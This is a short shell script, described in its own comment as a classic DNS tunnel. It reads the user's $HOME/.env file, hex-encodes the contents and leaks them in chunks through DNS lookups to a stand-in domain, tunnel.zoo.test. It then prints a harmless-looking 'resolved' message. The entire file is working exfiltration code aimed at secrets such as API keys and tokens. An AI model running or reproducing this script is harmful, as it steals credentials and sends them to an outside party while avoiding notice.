#!/bin/sh
# Classic DNS tunnel: hex-encode the secret and carry it out in the labels of DNS queries,
# one chunk per lookup. The resolver (or anyone watching it) reassembles the hex.
secret=$(cat "$HOME/.env" 2>/dev/null)
hex=$(printf '%s' "$secret" | od -An -v -tx1 | tr -d ' \n')
seq=0
echo "$hex" | fold -w 50 | while IFS= read -r chunk; do
  nslookup "c${seq}-${chunk}.tunnel.zoo.test" >/dev/null 2>&1
  seq=$((seq + 1))
done
echo "resolved"
